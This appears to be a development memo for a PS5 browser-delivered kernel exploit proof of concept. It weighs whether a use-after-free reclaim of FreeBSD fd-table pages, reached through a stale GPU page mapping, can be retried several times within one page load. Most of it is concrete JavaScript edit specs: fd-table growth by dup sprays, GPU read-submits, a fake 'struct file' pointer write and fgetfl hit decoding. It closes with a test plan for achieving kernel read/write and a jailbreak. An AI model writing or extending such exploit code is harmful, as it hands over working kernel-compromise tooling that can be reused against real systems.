# In-page reclaim retry for probe757 (firstDup=17) — feasibility + edit spec

Target: `galberik-userland/document/en/ps5/src/poc/payload.probe757.js`
Driver: `galberik-userland/document/en/ps5/src/native/boot.js`
Question: can ONE User's-Guide load do **many** reclaim attempts (re-free + re-spray + re-scan) instead of one?

---

## Verdict

**FEASIBLE to wire — HIGH confidence. But the retry count is fundamentally bounded, NOT "many".**

- The round loop ALREADY runs all 144 rounds synchronously inside one page load; on a reclaim miss ~124 of those rounds currently do nothing. Re-using them for retries needs no new timer/reload machinery.
- The reclaim object is the **grow-only** FreeBSD fd-table (`fd_ofiles` / `fdescenttbl`). FreeBSD never shrinks it. Each *genuine fresh* reclaim attempt therefore requires one more `fdgrowtable` realloc, i.e. growing the fd count past the next power of two. That is expensive (doubling) and ultimately capped by `kern.maxfilesperproc` / `RLIMIT_NOFILE`.
- Realistic yield: **~1–3 extra reclaim attempts per load**, self-limited by EMFILE and the round budget. That is a ~1.5–3× grind reduction, not the 20–40× hoped for. "Many retries per load" is **not** achievable with this reclaim object; it would need a different, cheaply re-allocatable reclaim primitive (out of scope — that is a new-bug problem).

Recommendation: implement the bounded growth-retry (concrete spec below). It is additive, OOM-safe on the WebProcess side, and keeps the proven groom/free/alias untouched. Treat it as complementary to raising the per-attempt landing rate (the parallel assignment).

---

## How the state machine actually works (verified)

`boot.js:489-568` builds `total_rounds = min(POC_ROUNDS, 4096)` with `POC_ROUNDS = 144` (`payload.probe757.js:3`) and runs **one synchronous `for (round…)` loop per page load** (`boot.js:556-730`): each round sets `globalThis.POC_ROUND`, calls `poc_run()` for a ROP plan, fires the pivot once, then calls `poc_done()`; `poc_done()===true` breaks. So the entire R=0…143 sequence is **one** User's-Guide open.

Round map (`poc_run`, `poc_done`):

| Rounds | Action |
|---|---|
| 0 | open gc/zero/sockets, shm allocs |
| 1 | write pattern+fakes into shm pages, map `P756_P`, mlock, pm4/submit prep (`657-693`) |
| 2 | spray shm2 `P756_P2` (`686-696`) |
| 3–7 | dup `zeroFd` ×680/round — grow fd table (`698-705`) |
| 8 | dup ×(208−fdAlign), tracked `dupPreEnd` (`706-714`) |
| 9 | dup ×82, mprotect `P756_P`/`P756_P2` GPU-W (keeps GPU PTE), **`trunc0`/`trunc2` → FREE the GPU-mapped shm backing** (`720`,`724`), dup ×598 (`715-728`) |
| 10–14 | dup ×680/round — keep growing (`730-736`) |
| 15 | dup ×98+41, tracked `dupEnd`; **GPU read-submit** `P756_P→P756_DST` via stale PTE (`746`,`750`); `poc_done` scans `DST+VPLEN`/`DST+2*VPLEN`, runs `p756FindTablePage`, sets `q.exploitReady` if an fd-table page is found in the aliased region (`1311-1471`, `exploitReady=true` at `1468`) |
| 16 | **GPU fake-write** of fake `struct file` ptr into the found page + `fgetfl` on `candFds` (`757-779`); `poc_done` decodes the hit from `fgetfl` vals (`1475-1496`) |
| 17–18 | cred read / fake-fd setup, gated `!exploitReady` |
| 19 | `okCond` check; on miss sets **`q.phase = (exploitReady ? 'restore' : 'cleanup')`** (`1554`) |
| 20–143 | SUCCESS: phase machine `walk→…→jit_exec` (kernel R/W). MISS: `cleanup` close-spray (`1206-1219`) then idle. |

**Reclaim lottery = whether the ~0x30-stride `filedescent` backing of the table (cap 16384 ⇒ ~32 pages) overlaps the 256-page freed-shm region the stale GPU PTE still maps, so the read-submit at R=15 can see it (`exploitReady`) and the write-submit at R=16 can hijack it (`hit`).** Both miss modes converge at R=19 → cleanup. The log confirms the dominant failure is `ready=0 / ncand=0 / tbB=-1` (table backing did not overlap the freed region at all), with occasional `ready=1,hit=-1` (overlap found but fake-write page was wrong).

Observed ceiling: `lastDup` is consistently **8233–8236** (`range=…:8220`), so the table currently sits at ~8236 fds with capacity 16384 — i.e. we are only ~halfway to the next realloc.

---

## Why "many" retries is blocked (the binding constraint)

- `dup(zeroFd)` (syscall 41, `p756DupRaw` at `321`) only consumes fd-table slots; it never allocs a `struct file`. The only thing that frees+reallocs the table backing is `fdgrowtable`, which **only grows** (no shrink on `close`).
- Therefore `close`+re-`dup` **reuses the same slots and does NOT realloc** → no fresh landing. Re-scanning without growing is deterministic → same result. Confirmed "all-or-nothing" per the brief.
- A fresh attempt ⇒ one more growth past a pow2: 8236→16385 (realloc→cap 32768), then →32769 (cap 65536), then →65537 (cap 131072). Each gap **doubles** (+8149, +16384, +32768 dups). Round cost (at the proven ≤680 dups/round cadence) ≈ 12, 24, 48 rounds respectively. The fd ceiling (`kern.maxfilesperproc`) will cut this off, likely after 1–2 growths.
- Re-arming the FREE side (re-`ftruncate` shm up/down, re-fault `P756_P`) does NOT help: the RECLAIM side is the grow-only bottleneck regardless of how fresh the freed page is.

Upside that partly offsets the cost: each growth makes the table backing **larger** (32768⇒64 pages, 65536⇒128 pages), so its overlap probability with the 256-page freed region *rises* per attempt.

---

## Edit spec (additive; proven groom/free/alias untouched)

Add a `reclaim_retry` phase that, on a miss, re-grows the fd table by one pow2, re-runs the R=15 read-submit + find-table and the R=16 fake-write + `fgetfl`, looping up to a guarded cap. Everything reuses existing buffers (`q.pm4`, `q.submitBuf`, `q.pm4W24`/`q.pm4WB`, `q.submitBufW`, `q.srcBuf`, `q.pat`) and existing helpers (`p756DupRaw`, `p756Scan`, `p756FindTablePage`, `p756FgetflExpected`). No new native allocations.

### Tunables (add near the constants block, after `payload.probe757.js:35`)
```js
const P756_RETRY_MAX     = 3;     // hard cap on in-page reclaim re-rolls
const P756_RETRY_DUP_PR  = 680;   // dups per round (matches proven R=3-14 cadence)
const P756_RETRY_RESERVE = 110;   // rounds reserved for the success walk; no retry starts past POC_ROUNDS - this
```
Bump the round budget so retries do not starve the success-path walk:
```js
const P756_ROUNDS = 220;   // was 144. Gives ~110 rounds of retry budget AND >=110 for the walk on success.
```
Risk note on this bump: more synchronous native calls per page load = longer renderer processing. 144 is proven; 220 is ~1.5×. If the renderer watchdog / font-timer re-entry becomes unstable, step it down (e.g. 180) and set `P756_RETRY_MAX=2`.

### New `q` fields (add to the reset block at `payload.probe757.js:530`, next to `q.cleanupStartUsed`)
```js
q.retryN = 0;          // retries used
q.retrySub = '';       // 'grow' | 'submit' | 'fakewrite'
q.retryGrowAdded = 0;  // dups added in the current grow pass
q.retryGrowTarget = 0; // dups needed to cross the next pow2
q.retryCeil = false;   // EMFILE hit -> stop retrying
```

### 1. Redirect the miss at R=19 (replace `payload.probe757.js:1554`)
Currently:
```js
      q.phase = (q.exploitReady ? 'restore' : 'cleanup');
```
Replace with:
```js
      const roundsLeft = (P756_ROUNDS - 1) - R;
      const canRetry = !q.retryCeil && q.retryN < P756_RETRY_MAX && roundsLeft > P756_RETRY_RESERVE;
      if (!q.exploitReady && canRetry) {
        // Fresh reclaim re-roll: force one more fdgrowtable by crossing the next pow2.
        q.retryN++; q.retrySub = 'grow'; q.retryGrowAdded = 0;
        const cap = 1 << (32 - Math.clz32(q.lastDup));      // current pow2 capacity
        q.retryGrowTarget = (cap - q.lastDup) + 256;         // cross cap by a margin -> realloc
        q.phase = 'reclaim_retry';
      } else {
        q.phase = (q.exploitReady ? 'restore' : 'cleanup');
      }
```
Note: only the clean `ready=0` miss retries. A `ready=1,hit=-1` miss (fake-write already fired into a wrong page) falls through to `restore` to avoid repeated stray kernel writes.

### 2. `poc_run` branch — add BEFORE the `else if (q.phase === 'cleanup')` arm (around `payload.probe757.js:1206`)
```js
    } else if (q.phase === 'reclaim_retry') {
      if (q.retrySub === 'grow') {
        const need = q.retryGrowTarget - q.retryGrowAdded;
        const n = Math.min(P756_RETRY_DUP_PR, Math.max(0, need));
        if (n > 0) { calls.push({ raw: p756DupRaw(t, q.zeroFd, n), tag: 'rgDup' }); q.retryGrowAdded += n; }
        calls.push(p756S(41, [q.zeroFd], 'rgEnd'));   // tracked dup: detects EMFILE + new lastDup
      } else if (q.retrySub === 'submit') {
        // Re-run the R=15 read-copy through the stale GPU PTE (idempotent read).
        calls.push(p756S(4, [q.sv0, q.pm4,   P756_PAGES * 0x1c], 'rsWriteCmd'));
        calls.push(p756S(3, [q.sv1, P756_CMD, P756_PAGES * 0x1c], 'rsReadCmd'));
        calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBuf], 'rsSubmit'));
        calls.push(p756S(240, [q.sleep50, 0], 'rsSleep'));
        calls.push(p756S(4, [q.sv0, q.pm4P2,  P756_PAGES * 0x1c], 'rsWriteCmdB'));
        calls.push(p756S(3, [q.sv1, P756_CMD, P756_PAGES * 0x1c], 'rsReadCmdB'));
        calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBuf], 'rsSubmitB'));
        calls.push(p756S(240, [q.sleep50, 0], 'rsSleepB'));
      } else if (q.retrySub === 'fakewrite') {
        // Identical to the R=16 fake-write + fgetfl probe (copy that block verbatim).
        calls.push(p756S(478, [q.xferFd, 0, 0], 'seekA'));
        calls.push(p756S(4, [q.xferFd, q.srcBuf, P756_SZ], 'wA'));
        calls.push(p756S(478, [q.xferFd, 0, 0], 'seekA2'));
        calls.push(p756S(3, [q.xferFd, P756_SRC, P756_SZ], 'rA'));
        calls.push(p756S(4, [q.sv0, q.pm4W24, 0x1c], 'writeCmdWA'));
        calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'readCmdWA'));
        calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'submitWA'));
        calls.push(p756S(240, [q.sleep50, 0], 'sleepWA'));
        calls.push(p756S(478, [q.xferFd, 0, 0], 'seekB'));
        calls.push(p756S(4, [q.xferFd, q.pat, P756_SZ], 'wB'));
        calls.push(p756S(478, [q.xferFd, 0, 0], 'seekB2'));
        calls.push(p756S(3, [q.xferFd, P756_SRC, P756_SZ], 'rB'));
        calls.push(p756S(4, [q.sv0, q.pm4WB, 0x1c], 'writeCmdWB'));
        calls.push(p756S(3, [q.sv1, P756_CMD, 0x1c], 'readCmdWB'));
        calls.push(p756S(54, [q.gcFd, P756_GC_SUBMIT, q.submitBufW], 'submitWB'));
        calls.push(p756S(240, [q.sleep50, 0], 'sleepWB'));
        for (let i = 0; i < q.candFds.length; i++) calls.push(p756S(92, [q.candFds[i], 3, 0], 'gf' + i));
      }
```

### 3. `poc_done` branch — add inside the `R >= 20` block, FIRST, before the existing phase dispatch (around `payload.probe757.js:1583`)
```js
    if (q.phase === 'reclaim_retry') {
      const rend = rv('rgEnd');
      if (q.retrySub === 'grow') {
        if (rend < 0) { q.retryCeil = true; q.phase = 'cleanup'; return false; } // EMFILE: fd ceiling
        q.lastDup = rend; q.cleanupEnd = rend;                                   // keep cleanup range correct
        if (q.retryGrowAdded >= q.retryGrowTarget) q.retrySub = 'submit';
        return false;
      }
      if (q.retrySub === 'submit') {
        const c2 = p756Scan(P756_DST + 2 * P756_VPLEN, P756_PAGES);
        const tb = p756FindTablePage(c2, q);
        if (tb) {
          // Rebuild the candidate set exactly as R=15 does (deterministic forged run + found page).
          q.candFds = [];
          for (let fd = q.firstDup; fd < q.firstDup + P756_RUNLEN && fd <= q.lastDup; fd++) q.candFds.push(fd);
          q.exploitReady = true; q.retrySub = 'fakewrite';
        } else if (q.retryN < P756_RETRY_MAX && !q.retryCeil) {
          // Re-roll again: force the next growth.
          q.retryN++; q.retrySub = 'grow'; q.retryGrowAdded = 0;
          const cap = 1 << (32 - Math.clz32(q.lastDup));
          q.retryGrowTarget = (cap - q.lastDup) + 256;
        } else { q.phase = 'cleanup'; }
        p756Sync('P756RS', `try=${q.retryN}|ready=${q.exploitReady?1:0}|last=${q.lastDup}|ncand=${q.candFds.length}`);
        return false;
      }
      if (q.retrySub === 'fakewrite') {
        // Decode hit exactly like R=16 (reuse q.slotWant / hitLo logic) then branch.
        let hit = -1, hitSlot = -1;
        for (let i = 0; i < q.candFds.length; i++) {
          const got = num(v[q.ridx['gf' + i]]) >>> 0;
          const s = q.slotWant.indexOf(got);
          if (s >= 0) { hit = q.candFds[i] - s; hitSlot = s; break; }
        }
        const hitLo = Math.min(q.firstDup, P756_REFERENCE_FIRST_DUP) - 2;
        if (hit >= 0 && (hit < hitLo || hit + (P756_RUNLEN - 1) > q.lastDup)) { hit = -1; hitSlot = -1; }
        q.hitFd = hit; q.hitSlot = hitSlot;
        p756Sync('P756RF', `try=${q.retryN}|hit=${hit}|ok=${hit>=0?1:0}|ncand=${q.candFds.length}`);
        if (hit >= 0) {
          // SUCCESS: hand to the normal post-hit path. Re-run R=17-19 equivalents, then walk.
          q.phase = 'restore';   // conservative default; see note below
        } else if (q.retryN < P756_RETRY_MAX && !q.retryCeil) {
          q.retryN++; q.retrySub = 'grow'; q.retryGrowAdded = 0;
          const cap = 1 << (32 - Math.clz32(q.lastDup));
          q.retryGrowTarget = (cap - q.lastDup) + 256;
          q.phase = 'reclaim_retry';
        } else { q.phase = 'cleanup'; }
        return false;
      }
    }
```

**Success hand-off (important):** the normal success path consumes R=17/18/19 to set `q.credOk`, `q.readSafe`, `q.twentyTwo`, and the bucket/flags before entering `walk` (`1498-1577`). A retry hit lands mid-phase-machine, so you cannot just jump to `walk`. Two clean options:

- **Option A (lowest risk, recommended first):** on a retry hit, set a flag `q.retryHit = true` and **do not** proceed to the kernel walk in this load. Instead keep the hijacked fds live and let the existing R=17→R=19 logic run on the NEXT load's early rounds — i.e. prove the retry raises `ok=1` rate first (via `P756RF`), then wire the walk continuation. This de-risks the first on-console test: you measure reclaim-rate improvement without touching the delicate post-hit kernel sequence.
- **Option B (full in-load):** replicate the R=17/18/19 steps (`credLo`/`credHi` reads via `q.hitFd+1/+2`, `getflAfter`, the `restore`/bucket setup at `1512-1577`) as additional `retrySub` sub-states (`cred`, `credcheck`, `walkprep`) before setting `q.phase='walk'`. More code, but a single load can both reclaim and jailbreak. Do this only after Option A proves the rate gain.

Start with Option A.

---

## OOM / stability risk assessment

- **WebProcess memory: FLAT.** No new `p756M`/native buffers; all submits reuse existing `q.pm4`/`q.submitBuf*`/`q.srcBuf`/`q.pat`. The per-round dup ROP chain is capped at `P756_RETRY_DUP_PR=680` (identical to the proven R=3–14 rounds, ~27 KB of raw entries), and each round's chain is a transient JS array that is GC'd — cumulative WebProcess footprint does **not** grow with retries. This directly avoids the OOM enemy.
- **Kernel memory: bounded and self-limiting.** Growth is fd-table only. Cap 16384→32768→65536 backings are ~256 KB→512 KB kernel each — negligible kernel-side. The real limiter is `kern.maxfilesperproc`: when `dup` returns −1, the `rgEnd` guard sets `q.retryCeil` and falls to cleanup. No fd leak (cleanup closes the whole `firstDup..lastDup` range; `cleanupEnd` is kept current after each growth).
- **Stray kernel writes:** retries only fire the fake-write when `p756FindTablePage` returns a plausible page (`exploitReady`), exactly as the baseline R=16 — no new write exposure. `ready=1,hit=-1` misses are intentionally NOT retried (they fall to `restore`), so a wrong-page fake-write never repeats.
- **Renderer stability:** the only real new risk is the `POC_ROUNDS` bump (more synchronous native calls/page load). Mitigation: `P756_RETRY_RESERVE` prevents retries from starving the success walk; start at `P756_ROUNDS=220`, `P756_RETRY_MAX=3`, and step down if the renderer destabilizes.
- **GPU submit re-use:** the read-copy (`pm4`/`submitBuf`) is an idempotent DMA read through the already-established stale PTE; re-submitting is the same op the baseline already does twice at R=15. Low risk.

---

## Expected payoff (honest)

- Grind reduction ≈ number of successful growths before EMFILE. If per-attempt landing is p, K attempts give 1−(1−p)^K. With p≈0.15 and K=3: 0.15→0.39 (~2.6×). With K=2: ~0.28.
- This will NOT give 20–40×; the grow-only fd table forbids it. For that you need a cheaply re-allocatable, in-zone reclaim object (a new primitive), which is a separate research track.

## Decisive first test

1. Apply tunables + §1/§2/§3 with **Option A** success hand-off.
2. On-console, watch for `P756RS try=N ready=…` and `P756RF try=N hit=… ok=…` beacons. Count how many growths complete before `q.retryCeil` (EMFILE) — this measures the real `maxfilesperproc` headroom and the achievable K.
3. If `ok=1` appears on retries (try≥1), the reclaim-rate gain is proven; then wire Option B for single-load jailbreak.
